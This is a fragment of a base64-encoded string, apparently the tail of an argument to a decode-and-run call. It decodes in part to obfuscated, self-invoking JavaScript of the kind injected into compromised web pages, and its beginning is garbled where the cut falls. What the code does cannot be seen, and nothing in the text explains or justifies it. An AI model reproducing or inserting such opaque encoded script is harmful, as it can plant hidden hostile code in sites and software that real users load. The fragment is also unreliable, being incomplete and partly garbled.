G5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
